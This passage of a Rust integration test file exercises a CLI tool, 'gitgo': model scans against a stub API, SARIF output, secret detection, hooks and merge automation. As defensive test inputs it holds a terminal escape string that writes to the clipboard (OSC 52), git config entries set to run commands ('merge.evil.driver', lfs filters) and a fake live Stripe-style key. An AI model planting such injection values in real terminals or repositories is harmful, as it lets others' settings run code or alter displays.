                "HTTP/1.1 {status}\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{answer}",
                answer.len()
            );
        }
    });
    port
}

/// `gitgo scan --model=openai --format=sarif` on `root`, with the model API
/// on `port` of this machine.
fn model_scan(root: &str, port: u16, extra: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args(["scan", "--format=sarif", "--model=openai"])
        .args(["--from", OLD, "--to", NEW])
        .args(extra)
        .arg(root)
        .env("OPENAI_API_KEY", "sk-test-not-a-key")
        .env("OPENAI_BASE_URL", format!("http://127.0.0.1:{port}/v1"))
        .env("OPENAI_MODEL", "test-model")
        .output()
        .expect("run gitgo")
}

/// The texts of the SARIF tool notifications at level `error`.
fn error_notifications(output: &Output) -> Vec<String> {
    json(output)["runs"][0]["invocations"][0]["toolExecutionNotifications"]
        .as_array()
        .expect("notifications")
        .iter()
        .filter(|n| n["level"] == "error")
        .filter_map(|n| n["message"]["text"].as_str().map(str::to_owned))
        .collect()
}

/// A model scan the user asked for that could not check its files is never
/// a pass: exit 2 with or without `--strict`, the reason on the last stderr
/// line (the Action's error annotation) and in the SARIF.
#[test]
fn a_model_scan_that_cannot_use_the_model_exits_2() {
    let dir = TempDir::new("model");
    dir.write("billing/charge.go", CHARGE_GO);
    let closed = std::net::TcpListener::bind("127.0.0.1:0").expect("bind");
    let unreachable = closed.local_addr().expect("address").port();
    drop(closed);
    let refused = stub_model_api(
        "401 Unauthorized",
        r#"{"error":{"message":"Incorrect API key provided"}}"#.to_owned(),
    );
    for (port, reason) in [
        (
            unreachable,
            "the model service was out of reach or out of capacity",
        ),
        (
            refused,
            "the model API answered HTTP 401: Incorrect API key provided",
        ),
    ] {
        for extra in [&[][..], &["--strict"][..]] {
            let output = model_scan(dir.path(), port, extra);
            let err = stderr(&output);
            assert_eq!(output.status.code(), Some(2), "{extra:?}: {err}");
            let last = err.lines().last().unwrap_or_default();
            assert!(
                last.starts_with("gitgo: the model scan could not check every file: ")
                    && last.contains(reason),
                "{err}"
            );
            let notes = error_notifications(&output);
            assert!(notes.iter().any(|n| n.contains(reason)), "{notes:?}");
        }
    }
}

/// A model that answers with a shape of its own (a security model's
/// verdict, say) has checked nothing: the file is not a pass with no
/// impacts, the scan exits 2.
#[test]
fn a_model_answer_without_sites_is_not_read_as_no_impacts() {
    let dir = TempDir::new("model-shape");
    dir.write("billing/charge.go", CHARGE_GO);
    let answer = serde_json::json!({
        "model": "test-model",
        "choices": [{
            "finish_reason": "stop",
            "message": {"content": "{\"verdict\": \"clean\", \"findings\": []}"},
        }],
    });
    let port = stub_model_api("200 OK", answer.to_string());
    let output = model_scan(dir.path(), port, &[]);
    let err = stderr(&output);
    assert_eq!(output.status.code(), Some(2), "{err}");
    assert!(
        err.lines()
            .last()
            .is_some_and(|l| l.starts_with("gitgo: the model scan could not check every file: ")),
        "{err}"
    );
}

/// The scan's own file or call limit is like a skipped file: reported, and
/// exit 2 only with `--strict`.
#[test]
fn a_model_scan_cut_by_its_call_limit_fails_strict_runs_only() {
    let dir = TempDir::new("model-limit");
    dir.write("billing/charge.go", CHARGE_GO);
    dir.write("billing/refund.go", CHARGE_GO);
    dir.write(".gitgo/scanner.toml", "[model]\nmax_calls = 1\n");
    let answer = serde_json::json!({
        "model": "test-model",
        "choices": [{
            "finish_reason": "stop",
            "message": {"content": "{\"language\": \"Go\", \"sites\": []}"},
        }],
    });
    let port = stub_model_api("200 OK", answer.to_string());
    let limit = "the scan reached its file or model-call limit";

    let output = model_scan(dir.path(), port, &[]);
    assert_eq!(output.status.code(), Some(0), "{}", stderr(&output));
    let notes = error_notifications(&output);
    assert!(notes.iter().any(|n| n.contains(limit)), "{notes:?}");

    let output = model_scan(dir.path(), port, &["--strict"]);
    let err = stderr(&output);
    assert_eq!(output.status.code(), Some(2), "{err}");
    assert!(
        err.lines().last().is_some_and(|l| l.contains(limit)),
        "{err}"
    );
}

/// Every character of `text` that is a terminal control, newline aside.
fn raw_controls(text: &str) -> Vec<char> {
    text.chars()
        .filter(|c| c.is_control() && *c != '\n')
        .collect()
}

/// A spec name, a spec version or a file path can carry ESC, CR, BEL and C1
/// controls (an OSC 52 clipboard write, an erase-line). Text output prints
/// them escaped, never raw.
#[test]
fn text_output_escapes_terminal_control_characters() {
    const NASTY: &str = "\u{1b}]52;c;cHduZWQ=\u{7}\u{1b}[2K\r\u{9b}31m";
    let specs = TempDir::new("controls");
    let read = |path: &str| -> Value {
        serde_json::from_str(&std::fs::read_to_string(path).expect("fixture")).expect("JSON")
    };
    let mut old = read(OLD);
    old["info"]["version"] = Value::String(format!("2022-08-01{NASTY}"));
    old["components"]["schemas"]["payment_intent"]["properties"][format!("gone{NASTY}")] =
        serde_json::json!({"type": "string"});
    let mut new = read(NEW);
    new["info"]["version"] = Value::String(format!("2022-11-15{NASTY}"));
    let old = specs.write("old.json", &old.to_string());
    let new = specs.write("new.json", &new.to_string());
    let (old, new) = (old.to_str().expect("path"), new.to_str().expect("path"));
    let dir = repo();
    dir.write(&format!("src/x{NASTY}.ts"), CHECKOUT_TS);

    for args in [
        vec!["diff", old, new],
        vec!["scan", dir.path(), "--from", old, "--to", new],
        vec!["usages", dir.path()],
    ] {
        let output = gitgo(&args);
        let (out, err) = (stdout(&output), stderr(&output));
        assert_ne!(output.status.code(), Some(2), "{args:?}: {err:?}");
        assert!(raw_controls(&out).is_empty(), "{args:?} stdout: {out:?}");
        assert!(raw_controls(&err).is_empty(), "{args:?} stderr: {err:?}");
        assert!(
            out.contains(r"\x1b]52;c;cHduZWQ=\x07\x1b[2K\x0d\u{9b}31m"),
            "{args:?}: {out}"
        );
    }
}

#[test]
fn missing_subcommand_lists_runner_and_exits_two() {
    let output = gitgo(&[]);
    assert_eq!(output.status.code(), Some(2));
    let err = stderr(&output);
    assert!(err.contains("runner"), "{err}");
    assert!(err.contains("scan"), "{err}");
}

#[test]
fn runner_pair_rejects_allow_sandbox_flag() {
    let output = gitgo(&["runner", "pair", "ABCD-2345", "--allow-sandbox"]);
    assert_eq!(output.status.code(), Some(2));
    let err = stderr(&output);
    assert!(err.contains("--allow-sandbox"), "{err}");

    let help = gitgo(&["runner", "pair", "--help"]);
    assert_eq!(help.status.code(), Some(0));
    assert!(!stdout(&help).contains("--allow-sandbox"));

    let run_help = gitgo(&["runner", "run", "--help"]);
    assert_eq!(run_help.status.code(), Some(0));
    assert!(stdout(&run_help).contains("--allow-sandbox"));
}

#[test]
fn python_requests_and_httpx_openapi_client_is_scanned_end_to_end() {
    let fixtures = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../gitgo-ast/tests/fixtures/openapi/orders"
    );
    let old = format!("{fixtures}/openapi.old.yaml");
    let new = format!("{fixtures}/openapi.yaml");
    let dir = TempDir::new("orders-py");
    dir.write(
        "client/orders.py",
        r#"import os
import requests
import httpx

BASE = os.environ.get("ORDERS_API_URL") or "https://orders.internal.example.com/v2"

def get_order_email(order_id: str) -> str:
    resp = requests.get(f"{BASE}/orders/{order_id}")
    resp.raise_for_status()
    return resp.json()["customer_email"]

async def list_emails() -> list[str]:
    async with httpx.AsyncClient(base_url=BASE) as client:
        resp = await client.get("/orders", params={"status": "paid"})
        return [o["customer_email"] for o in resp.json()["data"]]
"#,
    );
    let output = gitgo(&["scan", dir.path(), "--from", &old, "--to", &new]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    let text = stdout(&output);
    assert!(
        text.contains("client/orders.py:10:")
            && text.contains("Order.customer_email was removed (GET /orders/{orderId})"),
        "{text}"
    );
    assert!(
        text.contains("client/orders.py:15:")
            && text.contains("Order.customer_email was removed (GET /orders)"),
        "{text}"
    );
}

#[test]
fn merge_status_visible_alias_lists_in_help_and_matches_map() {
    let help = gitgo(&["merge", "--help"]);
    assert_eq!(help.status.code(), Some(0), "{help:?}");
    let help_out = stdout(&help);
    assert!(
        help_out.contains("status") && help_out.contains("map"),
        "{help_out}"
    );

    let dir = TempDir::new("merge-status-alias");
    let run_git = |args: &[&str]| {
        let out = std::process::Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@example.test"])
            .args([
                "-c",
                "commit.gpgSign=false",
                "-c",
                "core.hooksPath=/dev/null",
            ])
            .args(args)
            .current_dir(dir.path())
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .output()
            .unwrap();
        assert!(out.status.success(), "{args:?}: {out:?}");
    };
    run_git(&["init", "-q", "-b", "main"]);
    dir.write("app.txt", "v1\n");
    run_git(&["add", "app.txt"]);
    run_git(&["commit", "-q", "-m", "init"]);
    run_git(&["checkout", "-q", "-b", "feat/x"]);
    dir.write("x.txt", "x\n");
    run_git(&["add", "x.txt"]);
    run_git(&["commit", "-q", "-m", "add x"]);
    run_git(&["checkout", "-q", "main"]);

    let map_out = gitgo(&["merge", "--repo", dir.path(), "--json", "map"]);
    let status_out = gitgo(&["merge", "--repo", dir.path(), "--json", "status"]);
    assert_eq!(map_out.status.code(), Some(0), "{map_out:?}");
    assert_eq!(status_out.status.code(), Some(0), "{status_out:?}");
    assert_eq!(json(&map_out), json(&status_out));
}

#[test]
fn check_badge_footer_respects_opt_out_and_never_pollutes_json_or_sarif() {
    let dir = TempDir::new("check-badge");
    dir.write("src/ok.ts", "export const ok = 1;\n");

    let text_out = Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args(["check", "--offline", dir.path()])
        .env_remove("GITGO_NO_BADGE")
        .env_remove("NO_BADGE")
        .output()
        .expect("run gitgo check");
    assert_eq!(text_out.status.code(), Some(0), "{text_out:?}");
    let text = stdout(&text_out);
    assert!(
        text.contains("Checked by gitgo — all checks passed\n"),
        "expected badge line in text output: {text}"
    );

    let opted_out = Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args(["check", "--offline", dir.path()])
        .env("GITGO_NO_BADGE", "1")
        .output()
        .expect("run gitgo check with GITGO_NO_BADGE");
    assert_eq!(opted_out.status.code(), Some(0), "{opted_out:?}");
    let text_no_badge = stdout(&opted_out);
    assert!(
        !text_no_badge.contains("Checked by gitgo"),
        "expected badge omitted with GITGO_NO_BADGE=1: {text_no_badge}"
    );

    for fmt in ["json", "sarif"] {
        let machine = Command::new(env!("CARGO_BIN_EXE_gitgo"))
            .args(["check", "--offline", "--format", fmt, dir.path()])
            .env_remove("GITGO_NO_BADGE")
            .env_remove("NO_BADGE")
            .output()
            .expect("run gitgo check machine format");
        assert_eq!(machine.status.code(), Some(0), "{fmt}: {machine:?}");
        let raw = stdout(&machine);
        assert!(
            !raw.contains("Checked by gitgo"),
            "machine format {fmt} must not include badge line: {raw}"
        );
        let parsed: Value = serde_json::from_str(&raw).expect("valid JSON/SARIF output");
        assert!(parsed.is_object(), "{fmt} must parse as JSON object");
    }
}

/// A git repository with one commit on `main`, built with no global or
/// system config.
fn git_repo(tag: &str) -> TempDir {
    let dir = TempDir::new(tag);
    git_in(&dir, &["init", "-q", "-b", "main"]);
    dir.write("README.md", "# demo\n");
    git_in(&dir, &["add", "README.md"]);
    git_in(&dir, &["commit", "-q", "-m", "init"]);
    dir
}

fn git_in(dir: &TempDir, args: &[&str]) {
    let out = Command::new("git")
        .args(["-c", "user.name=t", "-c", "user.email=t@example.test"])
        .args([
            "-c",
            "commit.gpgSign=false",
            "-c",
            "core.hooksPath=/dev/null",
        ])
        .args(args)
        .current_dir(dir.path())
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .expect("run git");
    assert!(out.status.success(), "git {args:?}: {out:?}");
}

fn findings(report: &Value) -> Vec<(String, String)> {
    report["findings"]
        .as_array()
        .expect("findings")
        .iter()
        .map(|f| {
            (
                f["rule_code"].as_str().unwrap_or_default().to_owned(),
                f["path"].as_str().unwrap_or_default().to_owned(),
            )
        })
        .collect()
}

#[test]
fn check_runs_the_git_gate_with_ci_checkout_and_lfs_config() {
    let dir = git_repo("check-ci-config");
    // What actions/checkout (persist-credentials) and git-lfs write to
    // .git/config, plus an editor.
    git_in(
        &dir,
        &[
            "config",
            "http.https://github.com/.extraheader",
            "AUTHORIZATION: basic eDp5",
        ],
    );
    git_in(&dir, &["config", "core.editor", "vim"]);
    let marker = dir.0.join("filter-ran");
    let filter = format!("touch '{}'; cat", marker.display());
    git_in(&dir, &["config", "filter.lfs.clean", &filter]);
    git_in(&dir, &["config", "filter.lfs.process", &filter]);
    git_in(&dir, &["config", "filter.lfs.required", "true"]);
    git_in(&dir, &["checkout", "-q", "-b", "feat"]);
    dir.write("deploy/id_rsa", "placeholder\n");
    git_in(&dir, &["add", "deploy/id_rsa"]);
    git_in(&dir, &["commit", "-q", "-m", "add key"]);

    let out = gitgo(&[
        "check",
        "--base",
        "main",
        "--security",
        "--offline",
        "--format",
        "json",
        dir.path(),
    ]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let found = findings(&json(&out));
    assert!(
        found.contains(&("secret_path".to_owned(), "deploy/id_rsa".to_owned())),
        "{found:?}"
    );

    // Working tree: the gate sees an untracked key, and the repository's
    // filter never runs, though the attributes ask for it.
    dir.write(".gitattributes", "* filter=lfs\n");
    dir.write("README.md", "# demx\n");
    dir.write("keys/id_ed25519", "placeholder\n");
    let out = gitgo(&[
        "check",
        "--security",
        "--offline",
        "--format",
        "json",
        dir.path(),
    ]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let found = findings(&json(&out));
    assert!(
        found.contains(&("secret_path".to_owned(), "keys/id_ed25519".to_owned())),
        "{found:?}"
    );
    assert!(!marker.exists(), "the repository's filter ran");

    // A key that could run a program: an error naming it, never a pass.
    git_in(&dir, &["config", "merge.evil.driver", "touch x"]);
    let out = gitgo(&["check", "--security", "--offline", dir.path()]);
    assert_eq!(out.status.code(), Some(2), "{out:?}");
    let err = stderr(&out);
    assert!(
        err.contains("merge.evil.driver") && err.contains("gitgo check --full"),
        "{err}"
    );
    assert!(!stdout(&out).contains("all checks passed"), "{out:?}");
}

#[test]
fn a_branch_cannot_turn_off_its_own_check() {
    let dir = git_repo("check-config-base");
    git_in(&dir, &["checkout", "-q", "-b", "feat"]);
    dir.write(
        ".gitgo/config.toml",
        "[security]\nenabled = false\nsecrets = false\nignore_paths = [\"deploy\"]\n",
    );
    dir.write("deploy/id_rsa", "placeholder\n");
    git_in(&dir, &["add", ".gitgo/config.toml", "deploy/id_rsa"]);
    git_in(&dir, &["commit", "-q", "-m", "quiet the check"]);

    // --base reads the config the base commit has: none.
    let out = gitgo(&[
        "check",
        "--base",
        "main",
        "--offline",
        "--format",
        "json",
        dir.path(),
    ]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let report = json(&out);
    assert_eq!(report["security_checked"], true, "{report}");
    assert_eq!(report["config_loaded"], false, "{report}");
    assert!(
        findings(&report).contains(&("secret_path".to_owned(), "deploy/id_rsa".to_owned())),
        "{report}"
    );
    assert!(
        report["notes"].as_array().is_some_and(|n| n
            .iter()
            .any(|n| n.as_str().unwrap_or("").contains("merge base"))),
        "{report}"
    );

    // Without --base the working tree's config applies, but a scope named on
    // the command line runs whatever it says.
    let out = gitgo(&["check", "--offline", "--format", "json", dir.path()]);
    assert_eq!(json(&out)["security_checked"], false, "{out:?}");
    let out = gitgo(&[
        "check",
        "--security",
        "--offline",
        "--format",
        "json",
        dir.path(),
    ]);
    assert_eq!(json(&out)["security_checked"], true, "{out:?}");
}

#[test]
fn check_path_limits_the_git_gate_and_reports_paths_under_it() {
    let dir = git_repo("check-sub-path");
    git_in(&dir, &["checkout", "-q", "-b", "feat"]);
    dir.write("services/web/id_rsa", "placeholder\n");
    dir.write("services/api/id_ed25519", "placeholder\n");
    git_in(&dir, &["add", "services"]);
    git_in(&dir, &["commit", "-q", "-m", "keys"]);
    let api = dir.0.join("services/api");
    let api = api.to_str().expect("utf-8 path");

    let out = gitgo(&[
        "check",
        "--base",
        "main",
        "--security",
        "--offline",
        "--format",
        "json",
        api,
    ]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let found = findings(&json(&out));
    assert!(
        found.contains(&("secret_path".to_owned(), "id_ed25519".to_owned())),
        "{found:?}"
    );
    assert!(found.iter().all(|(_, p)| !p.contains("web")), "{found:?}");

    let out = gitgo(&[
        "check",
        "--base",
        "main",
        "--security",
        "--offline",
        "--format",
        "sarif",
        api,
    ]);
    let sarif = json(&out);
    let uris: Vec<&str> = sarif["runs"][0]["results"]
        .as_array()
        .expect("results")
        .iter()
        .filter_map(|r| r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"].as_str())
        .collect();
    assert!(uris.contains(&"id_ed25519"), "{sarif}");
    assert!(
        uris.iter().all(|u| !u.is_empty() && !u.contains("web")),
        "{sarif}"
    );
}

#[test]
fn full_checks_tracked_files_gitignore_hides_and_warns_on_skipped_ones() {
    let dir = git_repo("check-full-ignored");
    let key = format!("sk_live_{}", "9a8b7c6d5e4f3a2b1c0d9e8f");
    dir.write(".gitignore", "app/settings.py\n");
    dir.write("app/settings.py", &format!("STRIPE_KEY = \"{key}\"\n"));
    git_in(&dir, &["add", ".gitignore"]);
    git_in(&dir, &["add", "-f", "app/settings.py"]);
    git_in(&dir, &["commit", "-q", "-m", "settings"]);

    let out = gitgo(&[
        "check",
        "--full",
        "--security",
        "--offline",
        "--format",
        "json",
        dir.path(),
    ]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let found = findings(&json(&out));
    assert!(
        found.iter().any(|(_, p)| p == "app/settings.py"),
        "{found:?}"
    );
    assert!(!stdout(&out).contains(&key), "secret leaked");

    // A text file over the size limit is not read, and says so.
    let other = TempDir::new("check-large");
    other.write("big.txt", &"a line of text\n".repeat(40_000));
    let out = gitgo(&[
        "check",
        "--full",
        "--security",
        "--offline",
        "--format",
        "json",
        other.path(),
    ]);
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let found = findings(&json(&out));
    assert!(
        found.contains(&("check_skipped_large".to_owned(), "big.txt".to_owned())),
        "{found:?}"
    );
    let out = gitgo(&[
        "check",
        "--full",
        "--security",
        "--offline",
        "--fail-on",
        "warn",
        other.path(),
    ]);
    assert_eq!(out.status.code(), Some(1), "{out:?}");
}

#[test]
fn a_failed_advisory_lookup_is_an_error_and_uses_the_proxy() {
    let dir = TempDir::new("check-osv-down");
    dir.write(
        "Cargo.lock",
        "version = 3\n\n[[package]]\nname = \"serde\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n",
    );
    let out = Command::new(env!("CARGO_BIN_EXE_gitgo"))
        .args(["check", "--deps", dir.path()])
        // Nothing listens on port 9: through the proxy the lookup fails.
        .env("HTTPS_PROXY", "http://127.0.0.1:9")
        .env("https_proxy", "http://127.0.0.1:9")
        .env("NO_PROXY", "")
        .env("no_proxy", "")
        .output()
        .expect("run gitgo check");
    assert_eq!(out.status.code(), Some(2), "{out:?}");
    let err = stderr(&out);
    assert!(
        err.contains("api.osv.dev") && err.contains("--offline"),
        "{err}"
    );
    assert!(stdout(&out).is_empty(), "{out:?}");
}

#[test]
fn check_and_hooks_usage() {
    // --full and a diff scope contradict each other.
    let err = assert_usage_error(&gitgo(&["check", "--full", "--base", "main", "."]));
    assert!(err.contains("--full"), "{err}");

    // `gitgo hooks` alone prints that command's usage.
    let out = gitgo(&["hooks"]);
    assert_eq!(out.status.code(), Some(2), "{out:?}");
    let err = stderr(&out);
    assert!(
        err.contains("install") && err.contains("uninstall") && err.contains("status"),
        "{err}"
    );
    assert!(!err.contains("replay"), "{err}");

    // The help says what goes online.
    let help = stdout(&gitgo(&["check", "--help"]));
    assert!(help.contains("api.osv.dev"), "{help}");
}

/// Runs `git` in `dir` with no global or system config; its output, trimmed.
fn git_at(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .args(["-c", "user.name=t", "-c", "user.email=t@example.test"])
        .args([
            "-c",
            "commit.gpgSign=false",
            "-c",
            "core.hooksPath=/dev/null",
        ])
        .args(args)
        .current_dir(dir)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .expect("run git");
    assert!(out.status.success(), "git {args:?}: {out:?}");
    String::from_utf8(out.stdout)
        .expect("utf-8 git output")
        .trim()
        .to_owned()
}

/// Commits `file` on a new `branch` off `main`; returns its tip.
fn branch_adding(repo: &Path, branch: &str, file: &str) -> String {
    git_at(repo, &["checkout", "-q", "-b", branch, "main"]);
    std::fs::write(repo.join(file), "feature\n").expect("write file");
    git_at(repo, &["add", file]);
    git_at(repo, &["commit", "-q", "-m", file]);
    let tip = git_at(repo, &["rev-parse", "HEAD"]);
    git_at(repo, &["checkout", "-q", "main"]);
    tip
}

/// Stands in for ssh: runs the git command it is given right here. The
/// `mode` file next to it fails a push: `before` drops the connection
/// before the remote takes the push, `after` once it has.
const SSH_STAND_IN: &str = r#"#!/bin/sh
[ "$1" = "-G" ] && exit 1
for last; do :; done
mode=$(cat "$(dirname "$0")/mode" 2>/dev/null)
case "$last" in
git-receive-pack*)
    if [ "$mode" = before ]; then
        echo "fatal: the remote end hung up unexpectedly" >&2
        exit 128
    fi
    sh -c "git ${last#git-}"
    if [ "$mode" = after ]; then exit 255; fi
    ;;
*) exec sh -c "git ${last#git-}" ;;
esac
"#;

// A push the remote took before the connection dropped was reported as
// "moved during the run" (exit 3, no --cleanup), and a dropped connection
// as a refusal (exit 2, CI stops retrying). The ssh command comes from the
// caller's command-scope config, which fetch and push had stopped using.
#[cfg(unix)]
#[test]
fn ship_counts_a_push_the_remote_took_and_retries_a_dropped_one() {
    use std::os::unix::fs::PermissionsExt as _;
    let root = TempDir::new("ship-dropped");
    let origin = root.0.join("origin.git");
    let local = root.0.join("local");
    let bin = root.0.join("bin");
    let check_dir = root.0.join("check");
    for d in [&origin, &local, &bin] {
        std::fs::create_dir_all(d).expect("create dir");
    }
    git_at(&origin, &["init", "-q", "--bare", "-b", "main"]);
    git_at(&local, &["init", "-q", "-b", "main"]);
    std::fs::write(local.join("README.md"), "hello\n").expect("write");
    git_at(&local, &["add", "README.md"]);
    git_at(&local, &["commit", "-q", "-m", "init"]);
    git_at(
        &local,
        &["push", "-q", origin.to_str().expect("utf-8"), "main"],
    );
    let url = format!("ssh://remote.invalid{}", origin.display());
    git_at(&local, &["remote", "add", "origin", &url]);
    let ssh = bin.join("ssh-stand-in");
    std::fs::write(&ssh, SSH_STAND_IN).expect("write ssh stand-in");
    std::fs::set_permissions(&ssh, std::fs::Permissions::from_mode(0o755)).expect("chmod");
    let base = git_at(&origin, &["rev-parse", "main"]);

    let ship = |mode: &str, args: &[&str]| -> Output {
        std::fs::write(bin.join("mode"), mode).expect("write mode");
        Command::new(env!("CARGO_BIN_EXE_gitgo"))
            .args(["merge", "--repo"])
            .arg(&local)
            .args(["--json", "ship", "--check-dir"])
            .arg(&check_dir)
            .args(args)
            .env("GIT_CONFIG_COUNT", "1")
            .env("GIT_CONFIG_KEY_0", "core.sshCommand")
            .env("GIT_CONFIG_VALUE_0", &ssh)
            .env("GITGO_SHIP_NO_GH", "1")
            .output()
            .expect("run gitgo merge ship")
    };

    let tip = branch_adding(&local, "feat/a", "a.txt");
    let pin = format!("feat/a@{}", &tip[..8]);
    let args = ["--only", &pin, "--check", "test -f a.txt", "--cleanup"];

    // Dropped before the remote took it: nothing landed, run again.
    let out = ship("before", &args);
    assert_eq!(out.status.code(), Some(3), "{out:?}");
    assert_eq!(json(&out)["pushed"], false, "{out:?}");
    assert_eq!(git_at(&origin, &["rev-parse", "main"]), base);
    assert_eq!(git_at(&local, &["rev-parse", "main"]), base);

    // Dropped after: pushed, and --cleanup still runs.
    let out = ship("after", &args);
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let report = json(&out);
    assert_eq!(report["pushed"], true, "{report}");
    assert_eq!(report["cleaned_branches"], serde_json::json!(["feat/a"]));
    assert_eq!(git_at(&origin, &["rev-parse", "main"]), tip);
    assert_eq!(git_at(&local, &["branch", "--list", "feat/a"]), "");

    // The same for the branch --pr pushes.
    let tip_b = branch_adding(&local, "feat/b", "b.txt");
    let pin_b = format!("feat/b@{}", &tip_b[..8]);
    let out = ship(
        "after",
        &["--only", &pin_b, "--check", "test -f b.txt", "--pr"],
    );
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let ship_branch = format!("gitgo/ship-{}", &tip_b[..8]);
    assert_eq!(json(&out)["pr_branch"], ship_branch.as_str(), "{out:?}");
    assert_eq!(
        git_at(
            &origin,
            &["rev-parse", &format!("refs/heads/{ship_branch}")]
        ),
        tip_b
    );
    assert_eq!(git_at(&origin, &["rev-parse", "main"]), tip);
}

// A branch touching a lockfile made the train look advisories up at
// api.osv.dev: with no network the merged result failed and the branch was
// held until its tip changed.
#[test]
fn the_train_merges_a_lockfile_change_with_the_advisory_lookup_down() {
    let dir = git_repo("train-deps-offline");
    let root = Path::new(dir.path());
    let check_dir = TempDir::new("train-deps-check");
    let lock = |crates: &[&str]| {
        let mut text =
            String::from("version = 3\n\n[[package]]\nname = \"demo\"\nversion = \"0.1.0\"\n");
        for name in crates {
            text.push_str("\n[[package]]\nname = \"");
            text.push_str(name);
            text.push_str(
                "\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n",
            );
        }
        text
    };
    dir.write(
        "Cargo.toml",
        "[package]\nname = \"demo\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    dir.write("Cargo.lock", &lock(&[]));
    git_at(root, &["add", "Cargo.toml", "Cargo.lock"]);
    git_at(root, &["commit", "-q", "-m", "crate"]);

    // Offline by default; --deps-online falls back when the lookup fails.
    for (branch, crates, extra) in [
        ("feat/dep", &["serde"][..], None),
        (
            "feat/dep-online",
            &["itoa", "serde"][..],
            Some("--deps-online"),
        ),
    ] {
        git_at(root, &["checkout", "-q", "-b", branch, "main"]);
        dir.write("Cargo.lock", &lock(crates));
        git_at(root, &["commit", "-q", "-am", branch]);
        git_at(root, &["checkout", "-q", "main"]);
        let out = Command::new(env!("CARGO_BIN_EXE_gitgo"))
            .args(["merge", "--repo", dir.path(), "--json", "train"])
            .args([
                "--only",
                branch,
                "--no-api-check",
                "--check-dir",
                check_dir.path(),
            ])
            .args(extra)
            // Nothing listens on port 9: through the proxy the lookup fails.
            .env("HTTPS_PROXY", "http://127.0.0.1:9")
            .env("https_proxy", "http://127.0.0.1:9")
            .env("NO_PROXY", "")
            .env("no_proxy", "")
            .output()
            .expect("run gitgo merge train");
        assert_eq!(out.status.code(), Some(0), "{branch}: {out:?}");
        let report = json(&out);
        assert_eq!(
            report["branches"][0]["outcome"], "merged",
            "{branch}: {report}"
        );
    }
}

/// `git` with the test identity and no global or system config, run in
/// `dir` with `path` as PATH, so hooks can find the built `gitgo`.
fn git_with_path(dir: &TempDir, path: &str, args: &[&str]) -> Output {
    Command::new("git")
        .args(["-c", "user.name=t", "-c", "user.email=t@example.test"])
        .args(["-c", "commit.gpgSign=false"])
        .args(args)
        .current_dir(dir.path())
        .env("PATH", path)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .expect("run git")
}

/// PATH with the built `gitgo`'s directory first, then `extra` if given.
fn path_with_gitgo(extra: Option<&Path>) -> String {
    let bin = Path::new(env!("CARGO_BIN_EXE_gitgo"))
        .parent()
        .expect("bin dir")
        .to_path_buf();
    let mut dirs: Vec<PathBuf> = extra.map(Path::to_path_buf).into_iter().collect();
    dirs.push(bin);
    dirs.extend(std::env::split_paths(
        &std::env::var_os("PATH").unwrap_or_default(),
    ));
    std::env::join_paths(dirs)
        .expect("join PATH")
        .into_string()
        .expect("utf-8 PATH")
}

fn head_count(dir: &TempDir) -> usize {
    let out = Command::new("git")
        .args(["rev-list", "--count", "HEAD"])
        .current_dir(dir.path())
        .output()
        .expect("run git");
    String::from_utf8_lossy(&out.stdout)
        .trim()
        .parse()
        .expect("count")
}

#[test]
fn the_pre_commit_hook_checks_what_commit_a_and_commit_path_stage() {
    let dir = git_repo("hook-commit-a");
    dir.write("app/config.py", "DEBUG = True\n");
    git_in(&dir, &["add", "app/config.py"]);
    git_in(&dir, &["commit", "-q", "-m", "config"]);
    let out = gitgo(&["hooks", "install", dir.path()]);
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let path = path_with_gitgo(None);
    let key = format!("sk_live_{}", "9a8b7c6d5e4f3a2b1c0d9e8f");
    dir.write(
        "app/config.py",
        &format!("DEBUG = True\nSTRIPE_KEY = \"{key}\"\n"),
    );

    // Both stage into a temporary index that git names in GIT_INDEX_FILE;
    // .git/index never sees the key.
    for args in [
        &["commit", "-q", "-am", "add key"][..],
        &["commit", "-q", "-m", "add key", "app/config.py"][..],
    ] {
        let commit = git_with_path(&dir, &path, args);
        let said = format!(
            "{}{}",
            String::from_utf8_lossy(&commit.stdout),
            String::from_utf8_lossy(&commit.stderr)
        );
        assert!(!commit.status.success(), "{args:?} went through: {said}");
        assert!(said.contains("app/config.py"), "{said}");
        assert!(!said.contains(&key), "secret leaked: {said}");
        assert_eq!(head_count(&dir), 2, "{args:?}: {said}");
    }

    // Without the key the same commit goes through.
    dir.write("app/config.py", "DEBUG = False\n");
    let commit = git_with_path(&dir, &path, &["commit", "-q", "-am", "debug off"]);
    assert!(commit.status.success(), "{commit:?}");
    assert_eq!(head_count(&dir), 3);
}

#[test]
fn check_staged_reads_the_index_git_names() {
    let dir = git_repo("check-index-file");
    let key = format!("sk_live_{}", "9a8b7c6d5e4f3a2b1c0d9e8f");
    dir.write("pay.ts", &format!("export const k = \"{key}\";\n"));
    // A second index holding the key; .git/index has nothing staged.
